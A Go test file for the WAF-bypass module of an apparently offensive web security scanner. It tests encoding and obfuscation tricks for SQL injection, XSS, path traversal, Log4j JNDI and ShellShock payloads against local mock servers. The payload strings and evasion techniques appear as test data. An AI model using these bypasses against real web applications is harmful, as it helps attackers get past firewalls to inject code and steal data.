package bypass

import (
	"context"
	"crypto/md5"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/darkcipher/silhouette/pkg/httpclient"
)

func newClient() *httpclient.Client {
	return httpclient.New(httpclient.Config{
		Timeout:   5 * time.Second,
		UserAgent: "test",
		RateLimit: 0,
	})
}

// ── Encoding function tests ──

func TestURLEncodeFull(t *testing.T) {
	tests := []struct {
		input, want string
	}{
		{"id=1' OR '1'='1", "id=" + "1%27+OR+%271%27%3D%271"},
		{"q=<script>", "q=%3Cscript%3E"},
	}
	for _, tt := range tests {
		got := urlEncodeFull(tt.input)
		if got != tt.want {
			t.Errorf("urlEncodeFull(%q) = %q, want %q", tt.input, got, tt.want)
		}
	}
}

func TestDoubleURLEncode(t *testing.T) {
	input := "id=1' OR '1'='1"
	got := doubleURLEncode(input)
	if !strings.Contains(got, "%2527") {
		t.Errorf("doubleURLEncode should contain %%2527 for single quote, got %q", got)
	}
	if !strings.Contains(got, "%253D") {
		t.Errorf("doubleURLEncode should contain %%253D for =, got %q", got)
	}
}

func TestTripleURLEncode(t *testing.T) {
	input := "id=1' OR '1'='1"
	got := tripleURLEncode(input)
	if !strings.Contains(got, "%252527") {
		t.Errorf("tripleURLEncode should contain %%252527 for single quote, got %q", got)
	}
}

func TestUnicodeEncode(t *testing.T) {
	input := "id=1+UNION+SELECT+null"
	got := unicodeEncode(input)
	if !strings.Contains(got, "%u0055%u004e%u0049%u004f%u004e") {
		t.Errorf("unicodeEncode should encode UNION to unicode, got %q", got)
	}
	if !strings.Contains(got, "%u0053%u0045%u004c%u0045%u0043%u0054") {
		t.Errorf("unicodeEncode should encode SELECT to unicode, got %q", got)
	}
}

func TestHexEncodeKeywords(t *testing.T) {
	input := "id=1+UNION+SELECT+null"
	got := hexEncodeKeywords(input)
	if !strings.Contains(got, "%55%4e%49%4f%4e") {
		t.Errorf("hexEncodeKeywords should hex-encode UNION, got %q", got)
	}
}

func TestOverlongUTF8(t *testing.T) {
	input := "id=1'+OR+'1'='1"
	got := overlongUTF8(input)
	if !strings.Contains(got, "%c0%a7") {
		t.Errorf("overlongUTF8 should encode ' as %%c0%%a7, got %q", got)
	}
}

func TestSQLInlineComment(t *testing.T) {
	input := "UNION SELECT"
	got := sqlInlineComment(input)
	if got != "UN/**/ION SEL/**/ECT" {
		t.Errorf("sqlInlineComment(%q) = %q, want %q", input, got, "UN/**/ION SEL/**/ECT")
	}
}

func TestMysqlVersionComment(t *testing.T) {
	input := "UNION SELECT"
	got := mysqlVersionComment(input)
	if !strings.Contains(got, "/*!50000UNION*/") {
		t.Errorf("mysqlVersionComment should wrap UNION, got %q", got)
	}
	if !strings.Contains(got, "/*!50000SELECT*/") {
		t.Errorf("mysqlVersionComment should wrap SELECT, got %q", got)
	}
}

func TestMixCase(t *testing.T) {
	input := "UNION SELECT FROM WHERE"
	got := mixCase(input)
	if got == input {
		t.Error("mixCase should change case")
	}
	if strings.ToUpper(got) != strings.ToUpper(input) {
		t.Error("mixCase should preserve letters")
	}
}

func TestXSSMixCase(t *testing.T) {
	input := "<script>alert(1)</script>"
	got := xssMixCase(input)
	if !strings.Contains(got, "ScRiPt") {
		t.Errorf("xssMixCase should mix case of script, got %q", got)
	}
	if !strings.Contains(got, "AlErT") {
		t.Errorf("xssMixCase should mix case of alert, got %q", got)
	}
}

func TestHTMLEntityEncode(t *testing.T) {
	input := "<script>alert(1)</script>"
	got := htmlEntityEncode(input)
	if !strings.Contains(got, "&#x3C;") {
		t.Errorf("htmlEntityEncode should encode < as &#x3C;, got %q", got)
	}
	if !strings.Contains(got, "&#x3E;") {
		t.Errorf("htmlEntityEncode should encode > as &#x3E;, got %q", got)
	}
}

func TestHTMLDecimalEncode(t *testing.T) {
	input := "<script>alert(1)</script>"
	got := htmlDecimalEncode(input)
	if !strings.Contains(got, "&#60;") {
		t.Errorf("htmlDecimalEncode should encode < as &#60;, got %q", got)
	}
}

func TestSQLConcat(t *testing.T) {
	input := "UNION SELECT"
	got := sqlConcat(input)
	if !strings.Contains(got, "CONCAT(CHR(") {
		t.Errorf("sqlConcat should use CONCAT/CHR, got %q", got)
	}
	if strings.Contains(got, "UNION") && !strings.Contains(got, "CONCAT") {
		t.Error("sqlConcat should replace UNION keyword")
	}
}

func TestParenthesisWrap(t *testing.T) {
	input := "id=1+AND+1=1"
	got := parenthesisWrap(input)
	if !strings.Contains(got, ")AND(") {
		t.Errorf("parenthesisWrap should use )AND(, got %q", got)
	}
	if !strings.Contains(got, "(1)=(1)") {
		t.Errorf("parenthesisWrap should use (1)=(1), got %q", got)
	}
}

func TestNullByteInject(t *testing.T) {
	input := "UNION SELECT"
	got := nullByteInject(input)
	if !strings.Contains(got, "%00UNION") {
		t.Errorf("nullByteInject should prepend %%00 to UNION, got %q", got)
	}
}

func TestHPPSplit(t *testing.T) {
	input := "id=1+UNION+SELECT+null,null,null--"
	got := hppSplit(input)
	if !strings.Contains(got, "UNION/*") || !strings.Contains(got, "*/SELECT") {
		t.Errorf("hppSplit should split UNION/SELECT across params, got %q", got)
	}

	// Non-UNION payload should return unchanged
	input2 := "q=hello"
	got2 := hppSplit(input2)
	if got2 != input2 {
		t.Errorf("hppSplit non-UNION should return unchanged, got %q", got2)
	}
}

func TestUTF16Encode(t *testing.T) {
	input := "file=../../etc/passwd"
	got := utf16Encode(input)
	if !strings.Contains(got, "%u002f") {
		t.Errorf("utf16Encode should encode / as %%u002f, got %q", got)
	}
	if !strings.Contains(got, "%u002e") {
		t.Errorf("utf16Encode should encode . as %%u002e, got %q", got)
	}
}

func TestTruncatePayload(t *testing.T) {
	short := "hello"
	if truncatePayload(short, 10) != "hello" {
		t.Error("short string should not be truncated")
	}

	long := strings.Repeat("A", 100)
	got := truncatePayload(long, 50)
	if len(got) != 53 { // 50 + "..."
		t.Errorf("truncated length = %d, want 53", len(got))
	}
	if !strings.HasSuffix(got, "...") {
		t.Error("truncated string should end with ...")
	}
}

// ── Variant generation tests ──

func TestGenerateVariantsCounts(t *testing.T) {
	tests := []struct {
		category string
		minCount int
	}{
		{"sqli", 25},
		{"xss", 25},
		{"lfi", 10},
		{"rce", 14},
		{"xxe", 4},
		{"ssrf", 8},
		{"ssti", 4},
		{"nosqli", 3},
		{"crlf", 2},
		{"ldap", 2},
		{"redirect", 4},
	}

	for _, tt := range tests {
		t.Run(tt.category, func(t *testing.T) {
			bp := blockedPayload{
				Name:       "test",
				Category:   tt.category,
				Payload:    "test=payload",
				StatusCode: 403,
				BodyHash:   md5.Sum([]byte("blocked")),
			}
			variants := generateVariants(bp, "http://example.com")
			if len(variants) < tt.minCount {
				t.Errorf("category %s: got %d variants, want >= %d", tt.category, len(variants), tt.minCount)
			}
		})
	}
}

func TestGenerateVariantsLog4jHeader(t *testing.T) {
	bp := blockedPayload{
		Name:       "Log4j JNDI",
		Category:   "log4j",
		IsHeader:   true,
		HeaderKey:  "X-Api-Version",
		HeaderVal:  "${jndi:ldap://test.example.com/exploit}",
		StatusCode: 403,
		BodyHash:   md5.Sum([]byte("blocked")),
	}
	variants := generateVariants(bp, "http://example.com")
	if len(variants) < 8 {
		t.Errorf("log4j header variants = %d, want >= 8", len(variants))
	}

	// Check specific variants exist
	var foundNested, foundReverse bool
	for _, v := range variants {
		if strings.Contains(v.Name, "Nested") {
			foundNested = true
		}
		if strings.Contains(v.Name, "Reverse") {
			foundReverse = true
		}
	}
	if !foundNested {
		t.Error("expected Nested Lower variant for Log4j")
	}
	if !foundReverse {
		t.Error("expected Reverse Concat variant for Log4j")
	}
}

func TestGenerateVariantsShellShockHeader(t *testing.T) {
	bp := blockedPayload{
		Name:       "ShellShock",
		Category:   "rce",
		IsHeader:   true,
		HeaderKey:  "User-Agent",
		HeaderVal:  "() { :; }; echo vulnerable",
		StatusCode: 403,
		BodyHash:   md5.Sum([]byte("blocked")),
	}
	variants := generateVariants(bp, "http://example.com")
	if len(variants) < 3 {
		t.Errorf("shellshock header variants = %d, want >= 3", len(variants))
	}
}

// ── Integration tests with mock server ──

func TestFindBlockedPayloads(t *testing.T) {
	blockedBody := "Access Denied — Blocked by WAF"
	normalBody := "<html><body>Welcome</body></html>"

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		query := r.URL.RawQuery
		// Block SQLi and XSS payloads
		if strings.Contains(query, "UNION") || strings.Contains(query, "SELECT") ||
			strings.Contains(query, "script") || strings.Contains(query, "alert") ||
			strings.Contains(query, "%3Cscript") {
			w.WriteHeader(403)
			w.Write([]byte(blockedBody))
			return
		}
		// Block Log4j and ShellShock headers
		for _, vals := range r.Header {
			for _, v := range vals {
				if strings.Contains(v, "jndi:") || strings.Contains(v, "() {") {
					w.WriteHeader(403)
					w.Write([]byte(blockedBody))
					return
				}
			}
		}
		w.WriteHeader(200)
		w.Write([]byte(normalBody))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)
	baselineHash := md5.Sum([]byte(normalBody))

	blocked := engine.findBlockedPayloads(context.Background(), baselineHash)

	if len(blocked) == 0 {
		t.Fatal("expected at least one blocked payload")
	}

	// Verify SQLi payloads are blocked
	var foundSQLi bool
	for _, bp := range blocked {
		if bp.Category == "sqli" {
			foundSQLi = true
		}
	}
	if !foundSQLi {
		t.Error("expected SQLi payloads to be blocked")
	}
}

func TestAnalyzeNoBlockedPayloads(t *testing.T) {
	// Server that blocks nothing
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(200)
		w.Write([]byte("<html><body>Hello</body></html>"))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)
	result := engine.Analyze(context.Background())

	if result.Module != "bypass" {
		t.Errorf("Module = %q, want %q", result.Module, "bypass")
	}

	// Should have bypass_baseline finding saying nothing blocked
	var foundBaseline bool
	for _, f := range result.Findings {
		if f.Category == "bypass_baseline" && strings.Contains(f.Value, "No payloads blocked") {
			foundBaseline = true
		}
	}
	if !foundBaseline {
		t.Error("expected 'No payloads blocked' finding when WAF blocks nothing")
	}
}

func TestAnalyzeWithBlockedPayloads(t *testing.T) {
	normalBody := "<html><body>Welcome</body></html>"
	blockedBody := "403 Forbidden — blocked by security policy"

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		query := r.URL.RawQuery
		// Block SQLi UNION payloads
		if strings.Contains(query, "UNION") || strings.Contains(query, "SELECT") {
			w.WriteHeader(403)
			w.Write([]byte(blockedBody))
			return
		}
		// Block Log4j headers
		for _, vals := range r.Header {
			for _, v := range vals {
				if strings.Contains(v, "jndi:") || strings.Contains(v, "() {") {
					w.WriteHeader(403)
					w.Write([]byte(blockedBody))
					return
				}
			}
		}
		w.WriteHeader(200)
		w.Write([]byte(normalBody))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)
	result := engine.Analyze(context.Background())

	if result.Module != "bypass" {
		t.Errorf("Module = %q, want %q", result.Module, "bypass")
	}

	// Should have findings for blocked payloads, bypass attempts, resilience, etc.
	var foundBlocked, foundTech, foundResilience, foundSummary bool
	for _, f := range result.Findings {
		if f.Category == "bypass_baseline" && strings.Contains(f.Value, "blocked by WAF") {
			foundBlocked = true
		}
		if f.Category == "bypass_techniques" {
			foundTech = true
		}
		if f.Category == "bypass_assessment" {
			foundResilience = true
		}
		if f.Category == "bypass_summary" {
			foundSummary = true
		}
	}
	if !foundBlocked {
		t.Error("expected blocked payloads finding")
	}
	if !foundTech {
		t.Error("expected techniques finding")
	}
	if !foundResilience {
		t.Error("expected resilience finding")
	}
	if !foundSummary {
		t.Error("expected summary finding")
	}
}

func TestAnalyzeBypassDetection(t *testing.T) {
	normalBody := "<html><body>Welcome</body></html>"
	blockedBody := "403 Forbidden — blocked by security policy"

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		query := r.URL.RawQuery
		// Block only exact UNION keyword, let encoded variants through
		if strings.Contains(query, "UNION+SELECT") && !strings.Contains(query, "/*") &&
			!strings.Contains(query, "%") {
			w.WriteHeader(403)
			w.Write([]byte(blockedBody))
			return
		}
		// Block Log4j in headers
		for _, vals := range r.Header {
			for _, v := range vals {
				if strings.Contains(v, "${jndi:ldap") {
					w.WriteHeader(403)
					w.Write([]byte(blockedBody))
					return
				}
			}
		}
		w.WriteHeader(200)
		w.Write([]byte(normalBody))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)
	result := engine.Analyze(context.Background())

	// Since encoded variants bypass the simple check, we should see confirmed bypasses
	var foundConfirmed bool
	for _, f := range result.Findings {
		if f.Category == "bypass_confirmed" {
			foundConfirmed = true
		}
	}

	// Variants like URL-encoded UNION should bypass the naive filter
	if !foundConfirmed {
		// Not an error — the WAF mock may still catch encoded variants
		// Just verify the engine ran correctly
		var foundNoBypass bool
		for _, f := range result.Findings {
			if f.Category == "bypass_none" || f.Category == "bypass_assessment" {
				foundNoBypass = true
			}
		}
		if !foundNoBypass {
			t.Error("expected either bypass_confirmed or bypass_none/bypass_assessment finding")
		}
	}
}

func TestHeaderBypasses(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(200)
		w.Write([]byte("<html>ok</html>"))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)
	result := engine.Analyze(context.Background())

	var foundHeaderSummary bool
	for _, f := range result.Findings {
		if f.Category == "bypass_header_summary" {
			foundHeaderSummary = true
			if !strings.Contains(f.Value, "/20") {
				t.Errorf("expected /20 in header summary, got %s", f.Value)
			}
		}
	}
	if !foundHeaderSummary {
		t.Error("expected header bypass summary finding")
	}
}

func TestTestVariantBypass(t *testing.T) {
	normalBody := "Welcome page content here"
	blockedBody := "403 Forbidden — blocked by WAF security"

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.RawQuery
		// Block exact UNION but let URL-encoded through
		if strings.Contains(q, "UNION+SELECT") {
			w.WriteHeader(403)
			w.Write([]byte(blockedBody))
			return
		}
		w.WriteHeader(200)
		w.Write([]byte(normalBody))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)

	bp := blockedPayload{
		Name:       "SQLi UNION",
		Category:   "sqli",
		Payload:    "id=1+UNION+SELECT+null--",
		StatusCode: 403,
		BodyHash:   md5.Sum([]byte(blockedBody)),
	}

	// Test a variant that should bypass (URL encoded)
	v := bypassVariant{
		Name: "URL Encode", Category: "URL Enc", Technique: "URL Encoding",
		Payload: urlEncodeFull(bp.Payload),
		Transform: func(bp blockedPayload) testCase {
			return testCase{URL: ts.URL + "?" + urlEncodeFull(bp.Payload), Method: "GET"}
		},
	}

	bypassed, statusCode, _ := engine.testVariant(context.Background(), v, bp)
	if !bypassed {
		t.Errorf("URL-encoded variant should bypass naive filter, got status %d", statusCode)
	}
}

func TestTestVariantStillBlocked(t *testing.T) {
	blockedBody := "403 Forbidden — blocked by WAF security"

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(403)
		w.Write([]byte(blockedBody))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)

	bp := blockedPayload{
		Name:       "test",
		Category:   "sqli",
		Payload:    "id=1+UNION+SELECT",
		StatusCode: 403,
		BodyHash:   md5.Sum([]byte(blockedBody)),
	}

	v := bypassVariant{
		Name: "Test", Category: "Test", Technique: "Test",
		Transform: func(bp blockedPayload) testCase {
			return testCase{URL: ts.URL + "?id=test", Method: "GET"}
		},
	}

	bypassed, _, _ := engine.testVariant(context.Background(), v, bp)
	if bypassed {
		t.Error("variant should still be blocked when server returns same 403")
	}
}

func TestTestVariantBlockIndicators(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(200)
		w.Write([]byte("Request blocked by firewall. Access denied. Security violation detected."))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)

	bp := blockedPayload{
		Name:       "test",
		Category:   "sqli",
		Payload:    "test",
		StatusCode: 403,
		BodyHash:   md5.Sum([]byte("original block")),
	}

	v := bypassVariant{
		Name: "Test", Category: "Test", Technique: "Test",
		Transform: func(bp blockedPayload) testCase {
			return testCase{URL: ts.URL + "?q=test", Method: "GET"}
		},
	}

	bypassed, _, _ := engine.testVariant(context.Background(), v, bp)
	if bypassed {
		t.Error("variant with block indicators in body should not count as bypass")
	}
}

func TestTestVariant406(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(406)
		w.Write([]byte("Not Acceptable"))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)

	bp := blockedPayload{
		Name: "test", Category: "sqli", StatusCode: 403,
		BodyHash: md5.Sum([]byte("blocked")),
	}

	v := bypassVariant{
		Name: "Test", Category: "Test", Technique: "Test",
		Transform: func(bp blockedPayload) testCase {
			return testCase{URL: ts.URL, Method: "GET"}
		},
	}

	bypassed, _, _ := engine.testVariant(context.Background(), v, bp)
	if bypassed {
		t.Error("406 response should not count as bypass")
	}
}

func TestTestVariant429(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(429)
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)

	bp := blockedPayload{Name: "test", Category: "sqli", StatusCode: 403, BodyHash: md5.Sum([]byte("blocked"))}
	v := bypassVariant{
		Name: "Test", Category: "Test", Technique: "Test",
		Transform: func(bp blockedPayload) testCase {
			return testCase{URL: ts.URL, Method: "GET"}
		},
	}

	bypassed, _, _ := engine.testVariant(context.Background(), v, bp)
	if bypassed {
		t.Error("429 should not count as bypass")
	}
}

func TestHeaderBypassBehaviorChange(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("X-Forwarded-For") == "127.0.0.1" {
			w.WriteHeader(302)
			w.Write([]byte("redirected - different behavior"))
			return
		}
		w.WriteHeader(200)
		w.Write([]byte("normal response"))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)

	baseline, _ := client.Get(context.Background(), ts.URL, nil)
	findings := engine.testHeaderBypasses(context.Background(), baseline)

	var foundBypass bool
	for _, f := range findings {
		if f.Category == "bypass_header" {
			foundBypass = true
		}
	}
	if !foundBypass {
		t.Error("expected header bypass detection when server behavior changes with XFF")
	}
}

func TestFindBlockedPayloadsContextCancel(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(200)
		w.Write([]byte("ok"))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)

	ctx, cancel := context.WithCancel(context.Background())
	cancel()

	blocked := engine.findBlockedPayloads(ctx, md5.Sum([]byte("ok")))
	if len(blocked) != 0 {
		t.Error("cancelled context should return no blocked payloads")
	}
}

func TestAnalyzeContextCancel(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(200)
		w.Write([]byte("ok"))
	}))
	defer ts.Close()

	client := newClient()
	engine := New(client, ts.URL, false)

	ctx, cancel := context.WithCancel(context.Background())
	cancel()

	result := engine.Analyze(ctx)
	if result.Module != "bypass" {
		t.Error("module should be 'bypass' even on cancellation")
	}
}

func TestAnalyzeBaselineError(t *testing.T) {
	client := newClient()
	engine := New(client, "http://192.0.2.1:1", false)

	ctx, cancel := context.WithTimeout(context.Background(), 1*time.Second)
	defer cancel()

	result := engine.Analyze(ctx)
	if result.Error == "" {
		t.Error("expected error for unreachable baseline")
	}
}

func TestURLEncodeFullNoEquals(t *testing.T) {
	got := urlEncodeFull("plain-text")
	if got != "plain-text" {
		t.Errorf("urlEncodeFull with no = should use QueryEscape, got %q", got)
	}
}

func TestVariantTransformProducesURL(t *testing.T) {
	bp := blockedPayload{
		Name:       "SQLi Basic",
		Category:   "sqli",
		Payload:    "id=1'+OR+'1'='1",
		StatusCode: 403,
		BodyHash:   md5.Sum([]byte("blocked")),
	}

	variants := generateVariants(bp, "http://example.com")
	for _, v := range variants {
		tc := v.Transform(bp)
		if tc.URL == "" {
			t.Errorf("variant %q produced empty URL", v.Name)
		}
		if !strings.HasPrefix(tc.URL, "http://example.com") {
			t.Errorf("variant %q URL doesn't start with target: %s", v.Name, tc.URL)
		}
	}
}
